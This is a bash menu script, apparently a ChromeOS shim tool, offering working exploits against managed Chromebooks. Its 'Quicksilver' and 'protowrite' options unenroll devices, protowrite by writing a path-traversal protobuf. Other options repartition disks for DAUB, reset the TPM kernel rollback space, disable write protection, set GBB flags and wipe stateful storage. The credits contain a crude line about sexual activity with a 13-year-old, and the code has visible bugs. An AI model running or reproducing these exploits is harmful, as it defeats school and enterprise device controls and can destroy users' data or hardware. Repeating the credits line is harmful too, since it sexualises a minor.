#!/bin/bash

if ! ls /mnt 2>&1 >/dev/null; then
   mkdir /mnt
   mkdir /mnt/roota
   mkdir /mnt/rootb
   mkdir /mnt/newroot
   #making roota, rootb, and newroot is v1 prep
fi
#the above checks if /mnt exists and creates it
#this will be useful for things like mounting stateful and mounting partitions


# COLORS
red="\e[0;31m"
green="\e[0;32m"
yellow="\e[0;33m"
blue="\e[0;34m"
purple="\e[0;35m"
cyan="\e[1;36m"
bold="\e[1m"
boldred="\e[1;31m"
boldgreen="\e[1;32m"
boldyellow="\e[1;33m"
boldblue="\e[1;34m"
boldpurple="\e[1;35m"
pink="\x1b[38;5;5m"
orange="\033[38;5;208m"
reset="\e[0m"

colorecho() {
	color="$1"
	text="$2"
	echo -e "${1}$2$reset"
}



fail() {
    echo -e "${boldred}Error: $1${reset}" >&2
    exit 1
}

echo -e "Starting sh3mmxer..."
sleep 0.5
clear

echo -e "${cyan}${bold}"

echo -e "                 ▄▄▄▀▀▀█                                                                            
                █   █                                                                             
  ▄▀▀█▀▀█▀▄▄    █ ░ █            ▀▄▄▄▄▄▄▄▀▄▄▄▄▄▄▀     ▀▄▄▄▄▄▄▄▀▄▄▄▄▄▄▀   ▄▄▄▀    ▀▄▄▄    ▀▄▄▄▄▄▄▄▀
 █ ░▒█  ▒█▓█░   █░▒░█           ██▓██▀██▓██▒███▓██   ██▓██▀██▓██▒███▓██  ██▓██  ██▓██   ██▓██▀██▓█
█▒░▒░░  ▀░▀▀▀   █▒▓▒▄▀▀▓▄▄▄■▄  █▓▒▓ ▌ ▐ ▓▒▓█▌▐ ▓▒▓█ █▓▒▓ ▌ ▐ ▓▒▓█▌▐ ▓▒▓█   ▓▒▓▌▐▓▒▓    █▓▒▓ ▌ ▐ ▓▒
  ▀▀▀▀▀▄▄▄▄▄    █▓█▓░  ▐▐░▓█▌▌ █▒░▒▓   ▓▒░▒█  ▓▒░▒█ █▒░▒▓   ▓▒░▒█  ▓▒░▒█   ▀░▒░▀▒░▀    █▒░▒▓      
 ▄▄▄▄▄  ▐░▓█▓█  █ ░ ▒   █▓▒▓█░ █░ ░▓   ▓░ ░█  ▓░ ░█ █░ ░▓   ▓░ ░█  ▓░ ░█  ▓░ ░▌▐░ ░▓   █░ ░▓      
▐▓▒░░▒▄ ▄▒░ █▀  █░▒░▓   █▒░░▒▒ ██ ░░   ░░ ██  ░░ ██ ██ ░░   ░░ ██  ░░ ██ ▄▒░ ■  ■ ░▒▄  ██ ░░      
  ▀▀▀▀▄▄▄▄▀     █▀▀▀    █░▄▄▄▓ ▄▄▀▄▄   ▄▄▀▄▄  ▄▄▀▄▄ ▄▄▀▄▄   ▄▄▀▄▄  ▄▄▀▄▄ ▄▄▄▀    ▀▄▄▄▄ ▄▄▀▄▄      
               ▀▀     ■▀▀▀                                                                        ${reset}\n"
echo -e "  ${boldpurple}[1]${reset} quicksilver"
echo -e "  ${boldpurple}[2]${reset} pivot_root"
echo -e "  ${boldpurple}[3]${reset} UNRELEASED: shimboot alpine utils"
echo -e "  ${boldpurple}[4]${reset} credits"
echo -e "  ${boldpurple}[5]${reset} skip 5 minute dev mode wait"
echo -e "  ${boldpurple}[6]${reset} enable usbandaltfw"
echo -e "  ${boldpurple}[7]${reset} set gbb flags"
echo -e "  ${boldpurple}[8]${reset} disable wp"
echo -e "  ${boldpurple}[9]${reset} daub"
echo -e "  ${boldpurple}[b]${reset} Wipe stateful"
echo -e "  ${boldpurple}[b]${reset} bash"
echo -e "  ${boldpurple}[c]${reset} chromekiller"
echo -e "  ${boldpurple}[d]${reset} reset kernver"
echo -e "  ${boldpurple}[r]${reset} reboot"
echo -e "  ${boldpurple}[p]${reset} protowrite"
echo -e "  ${boldpurple}[q]${reset} Quit\n"

while true; do
    read -r choice
    case "$choice" in
        1)
set -eE
SCRIPT_DATE="[2025-12-15]"
clear
echo "Welcome to Quicksilver."
echo "Script date: ${SCRIPT_DATE}"
echo ""
echo "This will unenroll the device."
echo "Note that this exploit is patched in ChromeOS r143."
echo "Continue? (y/N)"
read -r action
case "$action" in
	[yY]) : ;;
	*) echo "Abort."; exit 1 ;;
esac

vpd -i RW_VPD -s re_enrollment_key="$(hexdump -e '1/1 "%02x"' -v -n 32 /dev/urandom)"
crossystem disable_dev_request=1 || :
crossystem disable_dev_request=1 # grunt weirdness

echo "Finished! Press enter to reboot."
read -rs
reboot -f
sleep infinity
            break
            ;;
        2)
            # Paste pivot_root code here
            break
            ;;
        3)
            echo "shimboot utils wont exist until v1 is released"
            break
            ;;
        4)
  printf "$green"
  echo "mercuryworkshop: og sh1mmer and sh1mmer payloads except ones with a credit here"
  echo "DAUB by crosbreaker found by hannah"
  echo "quicksilver by: emerwyi (idk discord bruh)"
  echo "emudhroll by: katie"
  echo "shimboot and pivot root shit by: ading2210 on github (idk discord bruh)"
  echo "kristine for helping with an error"
  echo "sudoh/evelyn: coding ts, kristine helped me with one error"
  echo "sudoh is a skid bro :whale: (yes im calling myself a skid)"
  echo "OlyB: making mrchromebox sh1mmer payload"
  echo "if i forgot anyone make a github issue and ill credit you"
  echo "crossystem: having esex with a 13yr at 17yr"
  echo "dmd: chromekiller payload idea and name"
  echo "erin minecraft, whypasswords: shxmm3r development"
  printf "$yellow"
  echo "duck: being a goat and giving ideas that will be added on v1"
  echo "also duck helped me w root a mount which this is huge for detecting version which will be needed im v1"
  prinf "$red"
  echo "crosbreaker: prebuilt sh1mmer shims used for the github actions script skidded from their sh1mmer thing"
  printf "$reset"
            break
            ;;
        5)
            # skip 5 min touchdev mode screen
            get_internal() {
  # get_largest_cros_blockdev does not work in BadApple.
  local ROOTDEV_LIST=$(cgpt find -t rootfs) # thanks stella
  if [ -z "$ROOTDEV_LIST" ]; then
    fail "could not parse for rootdev devices. this should not have happened."
  fi
  local device_type=$(echo "$ROOTDEV_LIST" | grep -oE 'blk0|blk1||nvme|sda' | head -n 1)
  case $device_type in
  "blk0")
    intdis=/dev/mmcblk0
      intdis_prefix="p"
    break
    ;;
  "blk1")
    intdis=/dev/mmcblk1
      intdis_prefix="p"
    break
    ;;
  "nvme")
    intdis=/dev/nvme0
      intdis_prefix="n"
    break
    ;;
  "sda")
    intdis=/dev/sda
      intdis_prefix=""
    break
    ;;
  *)
    fail "an unknown error occured. this should not have happened."
    ;;
  esac
}
mountlvm(){
  mkdir -p /localroot 
	mount ${intdis_prefix}$(get_booted_rootnum) /localroot -o ro
	# yes i know below is really inefficient, but the other way isnt work and i cant understand why
	sync # call just in case?
	mount --bind /dev /localroot/dev
	mount --bind /proc /localroot/proc
	mount --bind /sys /localroot/sys
	mount --bind /run /localroot/run
	chroot /localroot /sbin/vgchange -ay
  volgroup=$(chroot /localroot /sbin/vgscan | grep "Found volume group" | awk '{print $4}' | tr -d '"')
	if [ -b "/dev/$volgroup/unencrypted" ]; then
		echo "found volume group: $volgroup"
		mkdir "$stateful_mount"
		chroot /localroot /sbin/mkfs.ext4 -F /dev/$volgroup/unencrypted
    mount /dev/$volgroup/unencrypted "$stateful_mount"
	else
		echo "lvm fail, falling back on p1"
		chroot /localroot /sbin/mkfs.ext4 -F "$intdis_prefix"1 || fail "no stateful could be found/wiped"
    mount "$intdis_prefix"1 "$stateful_mount"
	fi
}
get_internal
mount "$intdis$intdis_prefix"1 /stateful || mountlvm
touch /stateful/.developer_mode
umount /stateful
echo "5 minute wait skipped"
sleep 2
            break
            ;;
        6)
            # usbandaltfw 
            crossystem dev_boot_usb=1
	crossystem dev_boot_legacy=1
	crossystem dev_boot_altfw=1
            
            break
            ;;
        7)
            # set gbb flags 
            colorecho "$purple" "make sure you run disable wp payload first if wp isnt disabled :D"
	colorecho "$purple" "reccomended gbb flags a0b1"
	read -p "enter gbb flags 0x" flags
	/usr/share/vboot/bin/set_gbb_flags.sh 0x${flags}

            break
            ;;
        8)
            #disable wp code
            colorecho "$purple" "make sure you physically to disable wp/use suzy q cable to disable wp before you run ts"
	read -p "are you sure about ts (you are idk why im prompting you tbh) [Y/n]" wpdisable
	case "$wpdisable" in
	[yY]) sleep 0 ;;
	*) echo "ABORT" && return 0 ;;
	esac
	flashrom --wp-disable

            break
            ;;
        9)
            #DAUB
            fail(){
	printf "$1\n"
	printf "exiting...\n"
	exit
}
main(){
  source /usr/sbin/write_gpt.sh
  load_base_vars
	intdis=$(get_fixed_dst_drive)
	if echo "$intdis" | grep -q '[0-9]$'; then
		intdis_prefix="$intdis"p
	else
		intdis_prefix="$intdis"
	fi
	clear
	menu
  echo
  read -p "Would you like to disable developer mode (skips beep) (Y/N)" -n 1 -r
  if [[ $REPLY =~ ^[Yy]$ ]]; then
	  crossystem disable_dev_request=1
  fi
  echo -e "\n\nDone! Run reboot -f to reboot."
}
menu() {
	echo "DAUB by crosbreaker, orginally found by Hannah. Script by Con, mariah scary, and kxtz"
	echo "https://crosbreaker.com"
	echo
	echo "(1) Setup DAUB"
	echo "(2) Exit Utility"
	# add undoing daub soon
	read -p "" -n 1 -r
	echo
	case "$REPLY" in
	1)
		echo "Setting up DAUB..."
		wipestate
		### credit to kxtz for fixing daub bootloop, this code is his
		OPPOSITE_KERN_ID="$(opposite_num $(get_booted_kernnum))"
		OPPOSITE_ROOT_ID="$(opposite_num $(get_booted_rootnum))"
		OPPOSITE_KERN_NAME=""
		OPPOSITE_ROOT_NAME=""
		case "${OPPOSITE_KERN_ID}" in
			2)
        OPPOSITE_KERN_NAME="KERN-A"
        ;;
			4)
        OPPOSITE_KERN_NAME="KERN-B"
        ;;
			*)
        OPPOSITE_KERN_NAME="SKID"
        ;;
		esac
		case "${OPPOSITE_ROOT_ID}" in
			2)
        OPPOSITE_ROOT_NAME="ROOT-A"
        ;;
			4)
        OPPOSITE_ROOT_NAME="ROOT-B"
        ;;
			*)
        OPPOSITE_ROOT_NAME="SKID"
        ;;
		esac
		cat <<EOF | fdisk "${intdis}"
d
${OPPOSITE_KERN_ID}
d
${OPPOSITE_ROOT_ID}
n
${OPPOSITE_KERN_ID}

+1K
n
${OPPOSITE_ROOT_ID}

+1K
t
${OPPOSITE_KERN_ID}
ChromeOS kernel
t
${OPPOSITE_ROOT_ID}
ChromeOS rootfs
x
n
${OPPOSITE_KERN_ID}
${OPPOSITE_KERN_NAME}
n
${OPPOSITE_ROOT_ID}
${OPPOSITE_ROOT_NAME}
r
w
EOF
		### end of kxtz code
		;;
	2)
		exit 0
		;;
	*)
		clear
		echo "invalid option"
		menu
		;;
	esac
}
get_fixed_dst_drive() {
	local dev
	if [ -z "${DEFAULT_ROOTDEV}" ]; then
		for dev in /sys/block/sd* /sys/block/mmcblk*; do
			if [ ! -d "${dev}" ] || [ "$(cat "${dev}/removable")" = 1 ] || [ "$(cat "${dev}/size")" -lt 2097152 ]; then
				continue
			fi
			if [ -f "${dev}/device/type" ]; then
				case "$(cat "${dev}/device/type")" in
				SD*)
					continue;
					;;
				esac
			fi
			DEFAULT_ROOTDEV="{$dev}"
		done
	fi
	if [ -z "${DEFAULT_ROOTDEV}" ]; then
		dev=""
	else
		dev="/dev/$(basename ${DEFAULT_ROOTDEV})"
		if [ ! -b "${dev}" ]; then
			dev=""
		fi
	fi
	echo "${dev}"
}
wipestate(){
  vgchange -ay #activate all volume groups
  volgroup=$(vgscan | grep "Found volume group" | awk '{print $4}' | tr -d '"')
	if [ -b "/dev/$volgroup/unencrypted" ]; then
		echo "found volume group: $volgroup"
		mkfs.ext4 -F /dev/$volgroup/unencrypted
	else
		echo "lvm fail, falling back on p1"
    mkfs.ext4 -F "$intdis""$intdis_prefix"1
	fi
}
get_booted_kernnum() {
  if $(expr $(cgpt show -n "$intdis" -i 2 -P) > $(cgpt show -n "$intdis" -i 4 -P)); then
    echo -n 2
  else
    echo -n 4
  fi
}
get_booted_rootnum() {
	expr $(get_booted_kernnum) + 1
}
opposite_num() {
  case "$1" in
    "2") echo -n 4;;
    "4") echo -n 2;;
    "3") echo -n 5;;
    "5") echo -n 3;;
    *) return 1;;
  esac
}
main
""daub
            
            break
            ;;
            
        a|A)
            # wipe stateful
            crosdev=$(get_largest_blockdev)
     if [[ "$crosdev" == "" ]]; then
      colorecho "$yellow" "no chrome os dev device found"
      return 1
    fi
	if [[ "$crosdev" == *"mmcblk" ]]; then
	 p="${crosdev}"
	else
	 p="${crosdev}p"
	fi	
	colorecho "$purple" "detected cros device $crosdev"
    read -p "this will wipe stateful are you sure about this? [Y/n] " statewipe
    case "$statewipe" in
    [yY]) : ;;
    *) echo "ABORT" && return 1;
    esac
    mkfs.ext4 -F -b 4096 -L H-STATE "${p}1"
    colorecho "$green" "done!"
    
            break
            ;;
            
        b|B)
            bash
            break
            ;;
        c|C)
            # chromekiller 
            
            clear
	printf "$red"
	echo "CHROME KILLER CREDITS"
	echo "dmd: idea and name"
	echo "evelyn: coding (or as much coding as flashrom -E is)"
    read -p "PRESS ENTER WHEN YOU ARE READY TO PROCEED   "
    clear
    echo "CHROME KILLER WIPES YOUR DEVICES FIRMWARE AND KILLS YOUR CHROMEBOOK"
    echo "THIS WILL KILL YOUR CHROMEBOOK"
    echo "THIS WILL KILL YOUR CHROMEBOOK"	
    echo "THIS WILL KILL YOUR CHROMEBOOK"	
    echo "THIS WILL KILL YOUR CHROMEBOOK"	
    echo "THIS WILL KILL YOUR CHROMEBOOK"	
    echo "THIS WILL KILL YOUR CHROMEBOOK"	
    echo "THIS WILL KILL YOUR CHROMEBOOK"	
    echo "THIS WILL KILL YOUR CHROMEBOOK"	
    echo "THIS WILL KILL YOUR CHROMEBOOK"	
    echo "THIS WILL KILL YOUR CHROMEBOOK"
    read -p "PRESS ENTER IF YOU CONFIRM   "
    clear
    printf "$red"
    echo "YOU WILL NOT BE ABLE TO USE YOUR CHROMEBOOK"
    echo "YOU WILL NOT BE ABLE TO USE YOUR CHROMEBOOK"	
    echo "YOU WILL NOT BE ABLE TO USE YOUR CHROMEBOOK"	
    echo "YOU WILL NOT BE ABLE TO USE YOUR CHROMEBOOK"	
    echo "YOU WILL NOT BE ABLE TO USE YOUR CHROMEBOOK"	
    echo "YOU WILL NOT BE ABLE TO USE YOUR CHROMEBOOK"	
    echo "YOU WILL NOT BE ABLE TO USE YOUR CHROMEBOOK"	
    echo "YOU WILL NOT BE ABLE TO USE YOUR CHROMEBOOK"	
    echo "YOU WILL NOT BE ABLE TO USE YOUR CHROMEBOOK"	
    echo "YOU WILL NOT BE ABLE TO USE YOUR CHROMEBOOK"	
    read -p "PRESS ENTER TO CONFIRM  "	
    clear
    printf "$orange"
    echo "THIS DOES IRREVERSIBLE DAMAGE TO YOUR CHROMEBOOK. DO NOT RUN THIS FOR A JOKE. WE WILL NOT PROVIDE ANY SUPPORT FOR YOUR CHROMEBOOK BEING BRICKED FROM THIS."
    read -p "type I AGREE in all caps to continue  " chromekiller
    if [[ "$chromekiller" != "I AGREE" ]]; then
      return 0
    fi
   read -p "type alr bro we get it in lowercase to continue " chromekiller2
   if [[ "$chromekiller2" != "type alr bro we get it" ]]; then
     return 0
   fi
   echo "alr"
            
            break
            ;;
            
            
        d|D)
            # reset kernver 
            
            # Copyright (c) 2010 The Chromium OS Authors. All rights reserved.
# Use of this source code is governed by a BSD-style license that can be
# found in the LICENSE file.
#
# lobotomized version of chromeos-tpm-recovery, only resets kernel space

tpmc=tpmc
crossystem=crossystem
awk=awk
initctl=initctl
daemon_was_running=
err=0
secdata_kernel=0x1008

tpm2_target() {
  # This is not an ideal way to tell if we are running on a tpm2 target, but
  # it will have to do for now.
  if [ -f "/etc/init/trunksd.conf" ]; then
    return 0
  else
    return 1
  fi
}

use_v0_secdata_kernel() {
  local fwid=$(crossystem ro_fwid)
  local major=$(printf "$fwid" | cut -d. -f2)
  local minor=$(printf "$fwid" | cut -d. -f3)

  # TPM1 firmware never supports the v1 kernel space format.
  if ! tpm2_target; then
    return 0
  fi

  # First some validity checks: X -eq X checks that X is a number. cut may
  # return the whole string if no delimiter found, so major != minor checks that
  # the version was at least somewhat correctly formatted.
  if [ $major -eq $major ] && [ $minor -eq $minor ] && [ $major -ne $minor ]; then
    # Now what we really care about: is this firmware older than CL:2041695?
    if [ $major -lt 12953 ]; then
      return 0
    else
      return 1
    fi
  else
    log "Cannot parse FWID. Assuming local build that supports v1 kernel space."
    return 1
  fi
}

log() {
  echo "$*"
}

quit() {
  log "ERROR: $*"
  restart_daemon_if_needed
  log "exiting"

  exit 1
}

log_tryfix() {
  log "$*: attempting to fix"
}

log_error() {
  err=$((err + 1))
  log "ERROR: $*"
}


log_warn() {
  log "WARNING: $*"
}

write_space () {
  # do not quote "$2", as we mean to expand it here
  if ! $tpmc write $1 $2; then
    log_error "writing to $1 failed"
  else
    log "$1 written successfully"
  fi
}

reset_rw_space () {
  local index=$1
  local bytes="$2"
  local size=$(printf "$bytes" | wc -w)
  local permissions=0x1

  if tpm2_target; then
    permissions=0x40050001
  fi

  if ! $tpmc definespace $index $size $permissions; then
    log_error "could not redefine RW space $index"
    # try writing it anyway, just in case it works...
  fi

  write_space $index "$bytes"
}

restart_daemon_if_needed() {
  if [ "$daemon_was_running" = 1 ]; then
    log "Restarting ${DAEMON}..."
    $initctl start "${DAEMON}" >/dev/null
  fi
}

# ------------
# MAIN PROGRAM
# ------------

if tpm2_target; then
  DAEMON="trunksd"
else
  DAEMON="tcsd"
fi

# TPM daemon may or may not be running

log "Stopping ${DAEMON}..."
if $initctl stop "${DAEMON}" >/dev/null 2>/dev/null; then
  daemon_was_running=1
  log "done"
else
  daemon_was_running=0
  log "(was not running)"
fi

# Is the state of the PP enable flags correct?

if ! tpm2_target; then
  if ! ($tpmc getpf | grep -q "physicalPresenceLifetimeLock 1" &&
      $tpmc getpf | grep -q "physicalPresenceHWEnable 0" &&
      $tpmc getpf | grep -q "physicalPresenceCMDEnable 1"); then
    log_tryfix "bad state of physical presence enable flags"
    if $tpmc ppfin; then
      log "physical presence enable flags are now correctly set"
    else
      quit "could not set physical presence enable flags"
    fi
  fi

  # Is physical presence turned on?

  if $tpmc getvf | grep -q "physicalPresence 0"; then
    log_tryfix "physical presence is OFF, expected ON"
    # attempt to turn on physical presence
    if $tpmc ppon; then
      log "physical presence is now on"
    else
      quit "could not turn physical presence on"
    fi
  fi
else
  if ! $tpmc getvf | grep -q 'phEnable 1'; then
    quit "Platform Hierarchy is disabled, TPM can't be recovered"
  fi
fi

if use_v0_secdata_kernel; then
  reset_rw_space $secdata_kernel "02  4c 57 52 47  1 0 1 0  0 0 0  55"
else
  reset_rw_space $secdata_kernel "10  28  0c  0  1 0 1 0  0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0"
fi

restart_daemon_if_needed

if [ "$err" -eq 0 ]; then
  log "Kernel rollback version has successfully been reset to factory defaults"
else
  log_error "An error occured..."
  exit 1
fi
            
            break
            ;;
            
            
        r|R)
            printf "$green"
	credits
	printf "$reset"
	echo "rebooting in 5 seconds"
	sleep 5s
	reboot

            break
            ;;
            
        p|P)
            # protowrite
            
            
stateful_mount=$(mktemp -d)
metadata=$(mktemp -d)
fail(){
	printf "$1\n"
	printf "exiting...\n"
	exit 1
}

proto_gaming(){
	printf '\x0a\x7f\x0a\x23unencrypted/../../../run/vpd/ro.txt\x10\x54\x1a\x56\x12\x54re_enrollment_key="'"$(hexdump -e '1/1 "%02x"' -v -n 32 /dev/urandom)"'"' | base64 -w0
}

get_fixed_dst_drive() {
	local dev
	if [ -z "${DEFAULT_ROOTDEV}" ]; then
		for dev in /sys/block/sd* /sys/block/mmcblk*; do
			if [ ! -d "${dev}" ] || [ "$(cat "${dev}/removable")" = 1 ] || [ "$(cat "${dev}/size")" -lt 2097152 ]; then
				continue
			fi
			if [ -f "${dev}/device/type" ]; then
				case "$(cat "${dev}/device/type")" in
				SD*)
					continue;
					;;
				esac
			fi
			DEFAULT_ROOTDEV="{$dev}"
		done
	fi
	if [ -z "${DEFAULT_ROOTDEV}" ]; then
		dev=""
	else
		dev="/dev/$(basename ${DEFAULT_ROOTDEV})"
		if [ ! -b "${dev}" ]; then
			dev=""
		fi
	fi
	echo "${dev}"
}

wipeandmountstate(){
    vgchange -ay
    volgroup=$(vgscan | grep "Found volume group" | awk '{print $4}' | tr -d '"')
	if [ -b "/dev/$volgroup/unencrypted" ]; then
		echo "found volume group: $volgroup"
		mkdir "$stateful_mount"
		mkfs.ext4 -F /dev/$volgroup/unencrypted
        mount /dev/$volgroup/unencrypted "$stateful_mount"
	else
		echo "lvm fail, falling back on p1"
		mkfs.ext4 -F "$intdis_prefix"1 || fail "no stateful could be found/wiped"
        mount "$intdis_prefix"1 "$stateful_mount"
	fi
}

checkcurrentstate(){
    echo "Checking current state..."
    vpdoutput=$(vpd -i RW_VPD -g "powerwash_count" 2>/dev/null)
    if [ "$vpdoutput" = "1" ]; then
        echo "Starting Part 2"
        part2
    else
        echo "Starting Part 1"
        part1
    fi
}

part1(){
    wipeandmountstate
    mkdir -p "$stateful_mount"/unencrypted
    touch "$stateful_mount"/unencrypted/.default_key_stateful_migration
    vpd -i RW_VPD -s "powerwash_count"="1"
    crossystem disable_dev_request=1
    umount "$stateful_mount"
    echo "Rebooting, please re-run this script after the update finishes. It may update multiple times, you need to wait for all of them to finish"
    sleep 10
    reboot -f
}

part2(){
    mkdir "$metadata"
    mount "$intdis_prefix"11 "$metadata"
    chattr -i "$metadata"/preseeder.proto
    rm -f "$metadata"/preseeder.proto
    proto_gaming | tee "$metadata"/preseeder.proto
    chattr +i "$metadata"/preseeder.proto
    sync
    umount "$metadata"
    sync
    vpd -i RW_VPD -d "powerwash_count"
    crossystem disable_dev_request=1
    echo "Go through setup, you will be unenrolled"
    sleep 5
    reboot -f
}

main(){
    . /usr/sbin/write_gpt.sh
    load_base_vars
    intdis=$(get_fixed_dst_drive)
	if echo "$intdis" | grep -q '[0-9]$'; then
		intdis_prefix="$intdis"p
	else
		intdis_prefix="$intdis"
	fi
    clear
	echo "Script by con, exploit and script updates made by emery"
	echo "Protowrite: root file write > unpatch Quicksilver > unenrollment"
	echo "This will unenroll your device"
	echo "Continue? (y/N)"
	read -r action
	case "$action" in
		[yY]) : ;;
		*) echo "Abort."; exit 1 ;;
	esac
    checkcurrentstate
}

main
            
            break
            ;;
        q|Q)
            clear
            exit 0
            ;;
    esac
done
